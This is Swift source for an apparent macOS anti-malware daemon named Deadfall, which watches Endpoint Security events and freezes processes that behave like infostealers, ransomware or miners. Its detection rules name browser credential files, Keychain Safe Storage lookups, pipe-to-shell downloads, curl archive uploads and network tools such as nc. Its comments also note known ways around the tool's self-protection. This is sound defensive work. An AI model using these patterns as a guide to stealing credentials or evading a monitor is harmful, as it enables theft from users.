// deadfalld — Deadfall's behavior engine. Runs as root from a LaunchDaemon.
//
// Apple only grants the Endpoint Security entitlement to approved vendors, so we
// read the same event stream through Apple's own entitled client, /usr/bin/eslogger.
// eslogger refuses to run unless its responsible process (this binary) has
// Full Disk Access; the app walks the user through granting it.
//
// On a high-confidence hit the offending process group is frozen with SIGSTOP and
// an incident is appended to incidents.jsonl, which the app watches. The user then
// chooses to end the process or let it continue.

import Foundation
import Darwin
import Security

let supportDir = "/Library/Application Support/Deadfall"
let incidentsPath = supportDir + "/incidents.jsonl"
let statusPath = supportDir + "/status.json"
let rootSettingsPath = supportDir + "/settings.json"
/// Written by root at the start of every script that installs, applies or removes the helper, and removed at its end.
/// Only root can write in this folder. The script that writes it may change Deadfall's pieces for two minutes.
// ponytail: root can forge the window, and root can always win in the end (unload the helper faster than it reacts).
// The fix is an Endpoint Security client of Deadfall's own that can deny events, which needs Apple's entitlement.
let markerPath = supportDir + "/.applying"
let helperPath = "/Library/PrivilegedHelperTools/local.deadfall.daemon"
let plistPath = "/Library/LaunchDaemons/local.deadfall.daemon.plist"
let watchedEvents = ["open", "close", "exec", "btm_launch_item_add", "xp_malware_detected",
                     "gatekeeper_user_override", "od_create_user", "screensharing_attach",
                     // Self-protection: who stops, pauses, renames, deletes or reconfigures Deadfall's own pieces.
                     // Not write: close with modified covers it, and write fires on every syscall.
                     // ponytail: get_task, remote_thread_create and thread_set_state (reading or injecting into Deadfall) aren't
                     // watched; they're noisy (debuggers, crash reporters) and need their own allow list. The catch log could
                     // also be made append-only with chflags sappnd, so even root has to clear the flag first.
                     // ponytail: writes through a shared mmap leave close's "modified" false and aren't seen; watching mmap
                     // means every library load on the system.
                     "signal", "proc_suspend_resume", "rename", "unlink", "truncate", "setmode", "setowner", "setflags",
                     "setacl", "link", "clone", "tcc_modify", "btm_launch_item_remove"]
/// File events fire constantly; their lines are decoded only when they name a path Deadfall cares about.
let fileEvents: Set<String> = ["open", "close", "rename", "unlink", "truncate", "setmode", "setowner", "setflags", "setacl", "link", "clone"]

// MARK: - Configuration (from the root-owned LaunchDaemon plist)

/// A program allowed to read something: by path (an app bundle or one executable), and by who signed it.
/// team "" means any signature or none, "*" means any developer signature, otherwise that exact team.
struct Allow {
    let path: String
    let team: String
    /// Only an absolute app bundle or a real file. "/" or a path with ".." in it would trust every program below it,
    /// so it matches nothing: the settings it comes from live in UserDefaults, which any program running as you can rewrite.
    init(_ d: [String: Any]) {
        let p = d["path"] as? String ?? ""
        var st = stat()
        let ok = p.hasPrefix("/") && !p.contains("/../") && !p.hasSuffix("/..")
            && (p.hasSuffix(".app") || (stat(p, &st) == 0 && st.st_mode & S_IFMT == S_IFREG))
        path = ok ? p : ""
        team = d["team"] as? String ?? ""
    }
    func matches(_ p: Proc) -> Bool {
        guard !path.isEmpty, p.exe == path || p.exe.hasPrefix(path.hasSuffix("/") ? path : path + "/") else { return false }
        return team.isEmpty || (team == "*" ? !p.teamID.isEmpty : team == p.teamID)
    }
}

/// Real files the user guarded: only the listed apps, and Apple's own services, may open them.
struct Guard {
    let label: String
    let root: String            // a file, or a folder ending in "/"
    let apps: [Allow]
    let anySigned: Bool         // any developer-signed app may read it too (the keychain: many apps use it)
}

func jsonArg(_ s: String) -> [String: Any] {
    (try? JSONSerialization.jsonObject(with: Data(s.utf8))) as? [String: Any] ?? [:]
}

struct Config {
    var home = ""
    var uid: uid_t = 0
    var bundle = "local.deadfall.app"
    var app = ""                        // Deadfall.app, which the helper reopens and keeps others from changing
    var decoys = Set<String>()
    var guards: [Guard] = []
    var trusted: [Allow] = []           // apps the user trusts to read decoys and guarded files, such as backup tools
    var response = "freeze"             // what a freezing rule does: freeze, end, or alert
    var endAfter: TimeInterval = 0      // end a frozen process nobody answered for after this long; 0 never
    var alertUntil: TimeInterval = 0    // learning mode: alert only until this time (seconds since 1970)
    var selftest = false
    var checkConfig = false
    var listRules = false

    init(_ argv: [String]) {
        var i = 1
        while i < argv.count {
            let value = i + 1 < argv.count ? argv[i + 1] : ""
            switch argv[i] {
            case "--home": home = value; i += 1
            case "--uid": uid = uid_t(value) ?? 0; i += 1
            case "--bundle": bundle = value; i += 1
            case "--app": app = value; i += 1
            case "--decoy": decoys.insert(value); i += 1
            case "--guard":
                let d = jsonArg(value)
                if let root = d["root"] as? String, !root.isEmpty {
                    guards.append(Guard(label: d["label"] as? String ?? "guarded file", root: root,
                                        apps: (d["apps"] as? [[String: Any]] ?? []).map(Allow.init), anySigned: d["anySigned"] as? Bool ?? false))
                }
                i += 1
            case "--trust": trusted.append(Allow(jsonArg(value))); i += 1
            case "--response": if ["freeze", "end", "alert"].contains(value) { response = value }; i += 1
            case "--end-after": endAfter = TimeInterval(value) ?? 0; i += 1
            case "--alert-until": alertUntil = TimeInterval(value) ?? 0; i += 1
            case "--selftest": selftest = true
            case "--check-config": checkConfig = true
            case "--rules": listRules = true
            default: break
            }
            i += 1
        }
    }
}

// MARK: - Event model (field names follow es_message_t, as eslogger documents)

struct Proc {
    var pid: Int32 = 0
    var exe = ""
    var teamID = ""
    var platform = false
    var signingID = ""
    var group: Int32 = 0        // process group
    var ppid: Int32 = 0
    var euid = -1
    var responsible: Int32 = 0  // the process macOS holds responsible for it, such as the app behind a helper
    var args: [String]? = nil   // for an exec, its arguments as the kernel recorded them, which the program can't rewrite

    init(_ d: [String: Any]?) {
        guard let d else { return }
        let token = d["audit_token"] as? [String: Any]
        pid = Int32(truncatingIfNeeded: token?["pid"] as? Int ?? 0)
        euid = token?["euid"] as? Int ?? -1
        exe = (d["executable"] as? [String: Any])?["path"] as? String ?? ""
        teamID = d["team_id"] as? String ?? ""
        platform = d["is_platform_binary"] as? Bool ?? false
        signingID = d["signing_id"] as? String ?? ""
        group = Int32(truncatingIfNeeded: d["group_id"] as? Int ?? 0)
        ppid = Int32(truncatingIfNeeded: d["ppid"] as? Int ?? 0)
        responsible = Int32(truncatingIfNeeded: (d["responsible_audit_token"] as? [String: Any])?["pid"] as? Int ?? 0)
    }
    init(pid: Int32, exe: String, teamID: String = "", platform: Bool = false) {
        self.pid = pid; self.exe = exe; self.teamID = teamID; self.platform = platform
    }
    var name: String { (exe as NSString).lastPathComponent }
}

enum Severity: String { case critical, high, medium, low }

struct Verdict {
    var rule: String
    var severity: Severity
    var title: String
    var detail: String
    var freeze: Bool
    var target = ""
    var resume: Int32 = 0       // a process to send SIGCONT: Deadfall, after something paused it
    var refreeze: Int32 = 0     // a frozen group someone else let continue: stop it again
}

/// Finds the first "path" string anywhere in a JSON value. Event payloads nest
/// file paths differently per event type and schema version.
func firstPath(_ v: Any?) -> String? {
    if let d = v as? [String: Any] {
        if let p = d["path"] as? String { return p }
        for (_, x) in d { if let p = firstPath(x) { return p } }
    } else if let a = v as? [Any] {
        for x in a { if let p = firstPath(x) { return p } }
    }
    return nil
}

/// Team ID for code signed through Apple, "apple" for Apple's own, "adhoc" for ad-hoc,
/// "self-signed" for a certificate Apple didn't issue (or a broken signature), nil when unsigned.
/// `quick` checks who signed it without rehashing every page of the program: for the storyline's labels only.
func signer(_ path: String, quick: Bool = false) -> String? {
    var code: SecStaticCode?
    guard isCode(path), SecStaticCodeCreateWithPath(URL(fileURLWithPath: path) as CFURL, [], &code) == errSecSuccess, let code else { return nil }
    var info: CFDictionary?
    guard SecCodeCopySigningInformation(code, SecCSFlags(rawValue: kSecCSSigningInformation), &info) == errSecSuccess,
          let d = info as? [String: Any], d[kSecCodeInfoIdentifier as String] != nil else { return nil }
    func satisfies(_ r: String) -> Bool {
        var req: SecRequirement?
        return SecRequirementCreateWithString(r as CFString, [], &req) == errSecSuccess
            && SecStaticCodeCheckValidity(code, SecCSFlags(rawValue: kSecCSDoNotValidateResources | (quick ? kSecCSDoNotValidateExecutable : 0)), req) == errSecSuccess
    }
    let flags = (d[kSecCodeInfoFlags as String] as? NSNumber)?.uint32Value ?? 0
    if flags & 0x2 != 0 { return "adhoc" }
    if let team = d[kSecCodeInfoTeamIdentifier as String] as? String, satisfies("anchor apple generic") { return team }
    return satisfies("anchor apple") ? "apple" : "self-signed"
}

/// A file or a bundle, the only things worth a signature check. Opening a pipe planted at a program's path waits
/// for a writer that never comes, and that would stop the event loop for good.
func isCode(_ path: String) -> Bool {
    var st = stat()
    return !path.isEmpty && stat(path, &st) == 0 && [S_IFREG, S_IFDIR].contains(st.st_mode & S_IFMT)
}

// MARK: - Behavior rules

struct Engine {
    let cfg: Config
    let writes = WriteWatch()

    // Spotlight, Time Machine, Quick Look, XProtect and iCloud's sync daemons read every file in their reach.
    // Trusted only when they run from the sealed, read-only system volume.
    static let sealedRoots = ["/System/", "/usr/libexec/", "/usr/sbin/", "/Library/Apple/"]
    static let indexers = ["mds", "mdworker", "mdsync", "corespotlightd", "backupd",
                           "com.apple.quicklook.ThumbnailsAgent", "QuickLookUIService", "XProtect",
                           "bird", "cloudd", "fileproviderd", "revisiond"]

    // Apple-signed tools that infostealers drive to copy and pack stolen files.
    static let shells: Set<String> = ["sh", "bash", "zsh", "dash", "ksh", "csh", "tcsh"]
    static let stealerTools: Set<String> = Set(["osascript", "cp", "ditto", "sqlite3", "zip", "python3", "perl",
                                                "ruby", "curl", "cat", "tar", "rsync", "base64", "scp", "nc",
                                                "node", "mv", "ln"]).union(shells)

    // Credential stores: only the browser that owns them should read them.
    struct Store { let label: String; let root: String; let teams: Set<String>; let app: String }
    static let stores: [Store] = [
        .init(label: "Chrome", root: "Library/Application Support/Google/Chrome/", teams: ["EQHXZ8M8AV"], app: "/Applications/Google Chrome"),
        .init(label: "Brave", root: "Library/Application Support/BraveSoftware/", teams: ["KL8N8XSYF4"], app: "/Applications/Brave Browser"),
        .init(label: "Edge", root: "Library/Application Support/Microsoft Edge/", teams: ["UBF8T346G9"], app: "/Applications/Microsoft Edge"),
        .init(label: "Vivaldi", root: "Library/Application Support/Vivaldi/", teams: ["4XF3XNRN6Y"], app: "/Applications/Vivaldi"),
        .init(label: "Opera", root: "Library/Application Support/com.operasoftware.Opera/", teams: ["A2P9LX4JPN"], app: "/Applications/Opera"),
        .init(label: "Firefox", root: "Library/Application Support/Firefox/Profiles/", teams: ["43AQ936H96"], app: "/Applications/Firefox"),
        .init(label: "Safari", root: "Library/Containers/com.apple.Safari/Data/Library/Cookies/", teams: [], app: "/Applications/Safari"),
    ]
    static let credentialFiles = ["/Login Data", "/Cookies", "/Web Data", "/Local State", "/Local Extension Settings/",
                                  "/logins.json", "/key4.db", "/cookies.sqlite", "Cookies.binarycookies"]

    // Mining software and the settings every miner is started with: a stratum pool address or a donation level.
    static let minerNames: Set<String> = ["xmrig", "xmr-stak", "minerd", "cpuminer", "ccminer", "nbminer", "t-rex", "lolminer",
                                          "phoenixminer", "ethminer", "nanominer", "srbminer-multi", "gminer", "teamredminer"]
    static let minerFlags = ["stratum+tcp://", "stratum+ssl://", "stratum2+tcp://", "--donate-level"]

    func isTrustedIndexer(_ p: Proc) -> Bool {
        p.platform && Self.sealedRoots.contains { p.exe.hasPrefix($0) } && Self.indexers.contains { p.name.hasPrefix($0) }
    }

    func evaluate(_ msg: [String: Any], now: Date = Date()) -> (Proc, Verdict)? {
        guard let event = msg["event"] as? [String: Any] else { return nil }
        let actor = Proc(msg["process"] as? [String: Any])
        if let x = event["exec"] as? [String: Any], Proc(x["target"] as? [String: Any]).name == "osascript" { lastAppleScript = now }
        if let hit = tamper(event, actor, now: now) { return hit }
        if let v = onChange(event, actor, now: now) { return (actor, v) }
        if let t = event["tcc_modify"] as? [String: Any] { return onPermission(t, actor) }

        if let open = event["open"] as? [String: Any], let path = firstPath(open["file"]) {
            return onOpen(actor, path).map { (actor, $0) }
        }
        if let close = event["close"] as? [String: Any], close["modified"] as? Bool == true,
           let path = firstPath(close["target"]) {
            return onWrite(actor, path).map { (actor, $0) }
        }
        if let exec = event["exec"] as? [String: Any] {
            var target = Proc(exec["target"] as? [String: Any])
            let args = exec["args"] as? [String] ?? []
            target.args = args
            return onExec(target, args).map { (target, $0) }
        }
        // Below, the event's process is the Apple service reporting it. The catch is about the program behind it, or,
        // when no program did it, the file itself (pid 0, so no chain of programs is told for it).
        if let btm = event["btm_launch_item_add"] as? [String: Any] {
            return ((btm["instigator"] as? [String: Any]).map { Proc($0) } ?? actor, onPersistence(btm))
        }
        if let xp = event["xp_malware_detected"] as? [String: Any] {
            let what = xp["malware_identifier"] as? String ?? "malware"
            let path = xp["detected_path"] as? String ?? firstPath(xp) ?? ""
            return (Proc(pid: 0, exe: path), Verdict(rule: "xprotect", severity: .critical, title: "XProtect found \(what)",
                                                     detail: "Apple's built-in scanner flagged \(path).", freeze: false, target: path))
        }
        if let gk = event["gatekeeper_user_override"] as? [String: Any] {
            let path = firstPath(gk) ?? "an app"
            return (Proc(pid: 0, exe: firstPath(gk) ?? ""), Verdict(rule: "gatekeeper-override", severity: .medium, title: "Gatekeeper warning bypassed",
                                                                    detail: "\(path) was opened after macOS warned it was unverified. Fake installers rely on this.",
                                                                    freeze: false, target: path))
        }
        if let od = event["od_create_user"] as? [String: Any] {
            let user = od["user_name"] as? String ?? "unknown"
            let by = (od["instigator"] as? [String: Any]).map { Proc($0) } ?? actor
            return (by, Verdict(rule: "new-user", severity: .high, title: "New user account created",
                                detail: "\(by.exe) created the account “\(user)”.", freeze: false))
        }
        if let ss = event["screensharing_attach"] as? [String: Any] {
            let from = ss["source_address"] as? String ?? "an unknown address"
            return (actor, Verdict(rule: "screen-sharing", severity: .high, title: "Someone started viewing this screen",
                                   detail: "A screen sharing session attached from \(from).", freeze: false))
        }
        return nil
    }

    func onOpen(_ p: Proc, _ path: String) -> Verdict? {
        guard !isTrustedIndexer(p), !cfg.trusted.contains(where: { $0.matches(p) }) else { return nil }
        if cfg.decoys.contains(path) {
            return Verdict(rule: "decoy", severity: .critical, title: "\(p.name) took the bait",
                           detail: "It opened a decoy that nothing legitimate on this Mac uses. Infostealers sweep this exact location.",
                           freeze: true, target: path)
        }
        let home = cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/"
        for s in Self.stores where path.hasPrefix(home + s.root) && Self.credentialFiles.contains(where: path.contains) {
            if s.teams.contains(p.teamID) { return nil }
            if !p.teamID.isEmpty && p.exe.hasPrefix(s.app) { return nil }            // signed browser build we don't know yet
            if p.platform && !Self.stealerTools.contains(p.name) { return nil }      // Apple system services
            return Verdict(rule: "browser-credentials", severity: .critical, title: "\(p.name) read \(s.label) passwords or cookies",
                           detail: "\(p.exe) opened \(s.label)'s credential store. Only \(s.label) itself should read it.",
                           freeze: true, target: path)
        }
        for g in cfg.guards where path == g.root || (g.root.hasSuffix("/") && path.hasPrefix(g.root)) {
            if p.platform && !Self.stealerTools.contains(p.name) { return nil }      // Apple system services
            if g.apps.contains(where: { $0.matches(p) }) { return nil }
            if g.anySigned && !p.teamID.isEmpty { return nil }
            let who = g.apps.isEmpty ? (g.anySigned ? "signed apps and Apple's own services" : "Apple's own services")
                                     : g.apps.map { (($0.path as NSString).lastPathComponent as NSString).deletingPathExtension }.joined(separator: ", ")
            return Verdict(rule: "guarded-file", severity: .critical, title: "\(p.name) read your \(g.label)",
                           detail: "\(p.exe) opened \(path). You guarded it so only \(who) may read it.", freeze: true, target: path)
        }
        return nil
    }

    func onExec(_ t: Proc, _ args: [String]) -> Verdict? {
        let a = args.dropFirst().joined(separator: " ")
        let al = a.lowercased()
        func hit(_ rule: String, _ sev: Severity, _ title: String, _ detail: String, freeze: Bool) -> Verdict {
            Verdict(rule: rule, severity: sev, title: title, detail: detail, freeze: freeze, target: t.exe)
        }
        if Self.minerNames.contains(t.name.lowercased()) || Self.minerFlags.contains(where: al.contains) {
            return hit("crypto-miner", .high, "A crypto miner started",
                       "\(t.name) started with crypto-mining settings. Miners burn your CPU and battery to earn money for someone else.", freeze: true)
        }
        switch t.name {
        case "osascript":
            if al.contains("display dialog") && (al.contains("hidden answer") || al.contains("password")) {
                return hit("fake-password-prompt", .critical, "A script is asking for your password",
                           "osascript is showing a password dialog. Infostealers use this to capture your login password.", freeze: true)
            }
            if al.contains("application \"finder\"") && al.contains("duplicate") {
                return hit("finder-file-grab", .high, "A script is copying your files through Finder",
                           "osascript is telling Finder to duplicate files, the way file-grabbing stealers collect documents.", freeze: true)
            }
        case "dscl":
            if al.contains("authonly") {
                return hit("password-check", .critical, "A program is testing your login password",
                           "dscl authonly was run. Stealers use it to confirm a captured password before using it.", freeze: true)
            }
        case "security":
            if al.contains("find-generic-password") && al.contains("safe storage") {
                return hit("browser-key", .critical, "A program asked for your browser's encryption key",
                           "The Safe Storage key decrypts saved browser passwords and cookies.", freeze: true)
            }
        case "curl":
            let uploads = a.contains(" -F ") || a.hasPrefix("-F ") || a.contains("--form") || a.contains("--data-binary") || a.contains(" -T ")
            let packed = a.contains("@/tmp/") || a.contains("@/private/tmp/") || a.contains("@/Users/Shared/") || al.contains(".zip")
            if uploads && packed {
                return hit("archive-upload", .high, "A packed archive is being uploaded",
                           "curl is sending an archive from a temporary folder, a common last step of data theft.", freeze: true)
            }
        case "killall", "pkill":
            if a.contains("Terminal") {
                return hit("terminal-killed", .medium, "A script closed Terminal",
                           "Malicious install commands often close Terminal to hide what ran.", freeze: false)
            }
        case "spctl":
            if al.contains("master-disable") || al.contains("global-disable") {
                return hit("gatekeeper-off", .high, "Gatekeeper is being turned off",
                           "Turning off Gatekeeper lets unsigned apps run without warning.", freeze: false)
            }
        case "sh", "bash", "zsh", "dash":
            let fetches = al.contains("curl") || al.contains("wget")
            let piped = al.range(of: #"\|\s*(ba|z|da)?sh\b"#, options: .regularExpression) != nil
            let decoded = al.range(of: #"base64\s+(-d|-D|--decode)"#, options: .regularExpression) != nil
            if args.contains("-c") && ((fetches && piped) || (decoded && piped)) {
                return hit("pipe-to-shell", .medium, "A downloaded script was piped straight into a shell",
                           "Paste-this-into-Terminal attacks run this way. If you didn't just run an installer, end it.", freeze: false)
            }
        default: break
        }
        // Unsigned code (no developer identity) launched from shared or hidden places.
        if !t.platform && t.teamID.isEmpty {
            if ["/tmp/", "/private/tmp/", "/Users/Shared/"].contains(where: t.exe.hasPrefix) {
                return hit("unsigned-temp", .medium, "Unsigned program started from a shared folder",
                           "\(t.exe) has no developer signature and runs from a folder any process can write to.", freeze: false)
            }
            let dir = (t.exe as NSString).deletingLastPathComponent
            if dir == cfg.home && t.name.hasPrefix(".") {
                return hit("hidden-home-binary", .high, "Hidden program started from your home folder",
                           "\(t.exe) is a hidden, unsigned program, a known macOS backdoor pattern.", freeze: true)
            }
        }
        return nil
    }

    /// Folders that hold the user's own files, the ones ransomware encrypts.
    var protectedRoots: [String] {
        let home = cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/"
        return ["Documents/", "Desktop/", "Pictures/", "Library/Mobile Documents/com~apple~CloudDocs/"].map { home + $0 }
    }

    func onWrite(_ p: Proc, _ path: String) -> Verdict? {
        guard protectedRoots.contains(where: path.hasPrefix),
              !path.contains("/."), !path.contains("/node_modules/"), !path.hasSuffix(".c9r"),   // dev folders, Cryptomator vaults
              !p.platform || WriteWatch.scriptable.contains(p.name),
              WriteWatch.looksEncrypted(path) else { return nil }
        let n = writes.record(p.pid, path)
        guard n >= WriteWatch.threshold else { return nil }
        writes.forget(p.pid)
        return Verdict(rule: "ransomware", severity: .critical, title: "\(p.name) is encrypting your files",
                       detail: "It rewrote \(n) of your files with unreadable, random-looking data in under \(Int(WriteWatch.window)) seconds, the way ransomware works. It was frozen before it reached the rest.",
                       freeze: true, target: path)
    }

    func onPersistence(_ btm: [String: Any]) -> Verdict {
        let exe = btm["executable_path"] as? String ?? ""
        let url = (btm["item"] as? [String: Any])?["item_url"] as? String ?? ""
        let by = Proc(btm["instigator"] as? [String: Any])
        let shown = exe.isEmpty ? url : exe
        let risky = ["/tmp/", "/private/tmp/", "/Users/Shared/"].contains(where: shown.hasPrefix)
            || shown.contains("/.")
            || (!exe.isEmpty && [nil, "adhoc", "self-signed"].contains(signer(exe)))
        return Verdict(rule: "persistence", severity: risky ? .high : .medium, title: "New startup item",
                       detail: "\(shown) will now start automatically" + (by.exe.isEmpty ? "." : ", added by \(by.name)."),
                       freeze: false, target: shown)
    }
}

// MARK: - Self-protection

extension Engine {
    /// Apple tools a script uses to stop or reconfigure things. Being Apple's doesn't vouch for whoever drove them.
    static let controlTools: Set<String> = ["launchctl", "kill", "killall", "pkill", "tccutil", "sfltool", "defaults"]
    static let driverTools = stealerTools.union(controlTools)
    /// Apple's programs through which quitting or pausing Deadfall is you: Force Quit, the Dock and Activity Monitor.
    static let you: Set<String> = ["/System/Library/CoreServices/loginwindow.app/Contents/MacOS/loginwindow",
                                   "/System/Library/CoreServices/Dock.app/Contents/MacOS/Dock",
                                   "/System/Applications/Utilities/Activity Monitor.app/Contents/MacOS/Activity Monitor"]
    /// Signals that neither stop nor end a program.
    static let harmless: Set<Int32> = [0, SIGCONT, SIGCHLD, SIGWINCH, SIGINFO, SIGURG, SIGIO]
    static let installer = "/System/Library/PrivateFrameworks/PackageKit.framework/"

    enum Part { case app, system, data }

    var appExe: String { cfg.app.isEmpty ? "" : cfg.app + "/Contents/MacOS/Deadfall" }
    var dataDir: String { (cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/") + "Library/Application Support/Deadfall/" }

    /// Which of Deadfall's own pieces a path is. The app counts only in /Applications, where installing makes it root's:
    /// a copy you build elsewhere is yours to replace. The data folder's Cage.noindex and Tor run other code on purpose.
    func part(_ path: String) -> Part? {
        if cfg.app.hasPrefix("/Applications/") && (path == cfg.app || path.hasPrefix(cfg.app + "/")) { return .app }
        if [helperPath, plistPath, incidentsPath, statusPath, rootSettingsPath, supportDir].contains(path) { return .system }
        if path + "/" == dataDir || path.hasPrefix(dataDir + "deadfall.sqlite")
            || ["Rules", "Quarantine"].contains(where: { path == dataDir + $0 || path.hasPrefix(dataDir + $0 + "/") }) { return .data }
        return nil
    }

    /// Deadfall's app, by its signature rather than its path, so the self-test's copy in build/ counts too.
    func isApp(_ p: Proc) -> Bool {
        (!appExe.isEmpty && p.exe == appExe) || (p.signingID == "local.deadfall.app" && !ownTeam.isEmpty && p.teamID == ownTeam)
    }

    /// Inside the window opened by root writing the marker: you applying settings, installing or turning protection off.
    func applying(_ p: Proc, _ now: Date) -> Bool { p.group > 0 && (applyingGroups[p.group] ?? .distantPast) > now }

    /// The rules that keep Deadfall itself from being stopped, blinded or changed. nil: not about Deadfall, or allowed.
    func tamper(_ event: [String: Any], _ actor: Proc, now: Date) -> (Proc, Verdict)? {
        guard actor.pid != getpid() else { return nil }
        func path(_ v: Any?) -> String? { (v as? [String: Any])?["path"] as? String }
        func hit(_ p: Proc, _ title: String, _ detail: String, freeze: Bool = true, severity: Severity = .critical, target: String = "") -> (Proc, Verdict) {
            (p, Verdict(rule: "tamper", severity: severity, title: title, detail: detail, freeze: freeze, target: target))
        }

        // Root writing the marker opens the window for the script that wrote it.
        if let f = (event["open"] as? [String: Any])?["file"] ?? (event["close"] as? [String: Any])?["target"],
           path(f) == markerPath, actor.euid == 0, actor.group > 1 {
            applyingGroups[actor.group] = now.addingTimeInterval(120)
            return nil
        }

        if let s = event["signal"] as? [String: Any] {
            return onSignal(actor, Proc(s["target"] as? [String: Any]), Int32(truncatingIfNeeded: s["sig"] as? Int ?? 0), now)
        }
        if let s = event["proc_suspend_resume"] as? [String: Any], s["type"] as? Int == 0 {        // 0 suspend, 1 resume
            return onSignal(actor, Proc(s["target"] as? [String: Any]), SIGSTOP, now)
        }

        if let exec = event["exec"] as? [String: Any] {
            let args = exec["args"] as? [String] ?? []
            var t = Proc(exec["target"] as? [String: Any])
            t.args = args
            let sub = args.dropFirst().first?.lowercased() ?? ""
            guard Self.controlTools.contains(t.name), args.dropFirst().joined(separator: " ").lowercased().contains("deadfall"),
                  !applying(t, now),
                  !(t.name == "launchctl" && ["asuser", "print", "list", "blame", "help", "version"].contains(sub)),     // asuser: how the helper reopens the app
                  !(t.name == "defaults" && !args.contains(where: { ["write", "delete", "rename", "import"].contains($0) }))
            else { return nil }
            return hit(t, "\(t.name) was used against Deadfall", "\(args.joined(separator: " ")) tries to stop or change Deadfall from outside it. Deadfall froze what ran it.", target: t.exe)
        }

        if let t = event["tcc_modify"] as? [String: Any] {
            let service = t["service"] as? String ?? "", identity = t["identity"] as? String ?? ""
            guard service.contains("AllFiles"), identity.contains("local.deadfall"),
                  t["update_type"] as? Int == 3 || t["right"] as? Int == 0,                             // deleted, or switched to denied
                  !applyingGroups.values.contains(where: { $0 > now }) else { return nil }
            let by = (t["instigator"] as? [String: Any]).map { Proc($0) } ?? actor
            let settings = by.platform && !Self.driverTools.contains(by.name)                         // System Settings or tccd: you, most likely
            return hit(by, "Full Disk Access for Deadfall's helper was turned off" + (by.exe.isEmpty ? "" : " by \(by.name)"),
                       "The helper keeps watching until it restarts, then it can't see file activity. Turn it back on in System Settings, Privacy & Security, Full Disk Access.",
                       freeze: !settings, severity: settings ? .high : .critical, target: identity)
        }

        if let b = event["btm_launch_item_remove"] as? [String: Any] {
            let item = b["item"] as? [String: Any] ?? [:]
            let what = [item["item_url"], item["app_url"], path((b["app"] as? [String: Any])?["executable"])].compactMap { $0 as? String }
            let by = (b["instigator"] as? [String: Any]).map { Proc($0) } ?? actor
            guard what.contains(where: { $0.contains("Deadfall") || $0.contains("local.deadfall") }), !ours(by),
                  !applyingGroups.values.contains(where: { $0 > now }) else { return nil }
            return hit(by, "Deadfall will no longer start at login", "\(what.first ?? "Deadfall") was removed from the items macOS starts on its own" + (by.exe.isEmpty ? "." : ", by \(by.name)."),
                       freeze: false, severity: .high, target: what.first ?? "")
        }

        // Changing Deadfall's files: its app, its helper and startup file, its records, and its scan memory, rules and quarantine.
        let paths: [String]
        if let c = event["close"] as? [String: Any] {
            guard c["modified"] as? Bool == true, let p = path(c["target"]) else { return nil }
            paths = [p]
        } else if let r = event["rename"] as? [String: Any] {
            let d = r["destination"] as? [String: Any], new = d?["new_path"] as? [String: Any]
            let into = path(d?["existing_file"]) ?? path(new?["dir"]).map { $0 + "/" + (new?["filename"] as? String ?? "") } ?? firstPath(d)
            paths = [path(r["source"]), into].compactMap { $0 }
        } else if let l = (event["link"] ?? event["clone"]) as? [String: Any] {
            // A hard link to one of Deadfall's files lets its writes show under another name; a clone drops a file in unwritten.
            let into = path(l["target_dir"]).map { $0 + "/" + (l["target_filename"] as? String ?? l["target_name"] as? String ?? "") }
            paths = [event["link"] != nil ? path(l["source"]) : nil, into].compactMap { $0 }
        } else if let k = ["unlink", "truncate", "setmode", "setowner", "setflags", "setacl"].first(where: { event[$0] != nil }),
                  let p = path((event[k] as? [String: Any])?["target"]) {
            paths = [p]
        } else { return nil }
        guard let (touched, what) = paths.lazy.compactMap({ p in self.part(p).map { (p, $0) } }).first,
              !applying(actor, now),
              !(actor.euid == 0 && actor.platform && actor.exe.hasPrefix(Self.installer)),              // Apple's Installer, updating Deadfall
              !(what == .data && (ours(actor) || ours(procAt(actor.ppid))))                             // Deadfall, and yarac compiling its rules
        else { return nil }
        // ponytail: Homebrew's yara and yarac are user-writable, so a trojaned yarac gets the same allowance as Deadfall.
        // Root moving the app gets an alert: Finder asking for your password to move it does the same.
        return hit(actor, "\(actor.name) tried to tamper with Deadfall", "\(actor.exe) changed \(touched), part of Deadfall. Malware does this to switch off what would catch it.",
                   freeze: !(actor.euid == 0 && what == .app), target: touched)
    }

    /// Signals: stopping or ending Deadfall or its helper, and letting a frozen program go behind your back.
    func onSignal(_ s: Proc, _ t: Proc, _ sig: Int32, _ now: Date) -> (Proc, Verdict)? {
        guard sig != 0, s.pid != getpid() else { return nil }
        if sig == SIGCONT, t.group > 1, let leader = frozenGroups[t.group] {
            guard execPath(t.group) == leader else { frozenGroups[t.group] = nil; return nil }           // gone, and the number reused
            if ours(s) { frozenGroups[t.group] = nil; return nil }                                        // you pressed Let it continue
            // Root, such as the password fallback for that. Not launchd: any program can ask it to signal its own jobs (launchctl kill).
            if s.euid == 0 && s.pid != 1 { return nil }
            var v = Verdict(rule: "tamper", severity: .critical, title: "\(s.name) tried to unfreeze \(t.name)",
                            detail: "\(s.exe) tried to let \(t.name) continue behind your back. Deadfall froze it again.", freeze: s.pid != 1, target: t.exe)
            v.refreeze = t.group
            // The shell that started it: fg, or closing its Terminal window, which wakes stopped jobs to hang them up. That's
            // you, or code that was never frozen anyway, so it stays frozen quietly and the shell is left alone.
            if s.platform && Self.shells.contains(s.name) && s.pid == t.ppid {
                v.severity = .low; v.freeze = false
                v.title = "\(t.name) stays frozen"
                v.detail = "\(s.name), the shell that started it, tried to let it continue. Decide what happens to it in Deadfall."
            }
            return (s, v)
        }
        let toApp = isApp(t), toHelper = t.exe == selfExe || (esPID > 0 && t.pid == esPID)      // this helper's eslogger, not one you run
        guard toApp || toHelper, !Self.harmless.contains(sig), s.pid != 1, !ours(s), !applying(s, now) else { return nil }
        // Force Quit, the Dock and Activity Monitor are you. Any other Apple program gets an alert, and its script and kill
        // tools are frozen: they say nothing about who drove them.
        let apple = s.platform && !Self.driverTools.contains(s.name)
        if toApp && s.platform && Self.you.contains(s.exe) { return nil }
        let stop = [SIGSTOP, SIGTSTP, SIGTTIN, SIGTTOU].contains(sig)
        // Apple's own services stopping the helper get an alert: freezing one of them could hang the Mac.
        var v = Verdict(rule: "tamper", severity: .critical, title: "\(s.name) tried to stop \(toApp ? "Deadfall" : "Deadfall's helper")",
                        detail: "\(s.exe) sent \(t.name) a signal to \(stop ? "pause" : "quit") it. " + (toApp ? (stop ? "Deadfall resumed itself." : "Deadfall opened itself again.") : (stop ? "Deadfall resumed it." : "macOS starts it again on its own.")),
                        freeze: !apple, target: t.exe)
        if stop { v.resume = t.pid }
        return (s, v)
    }

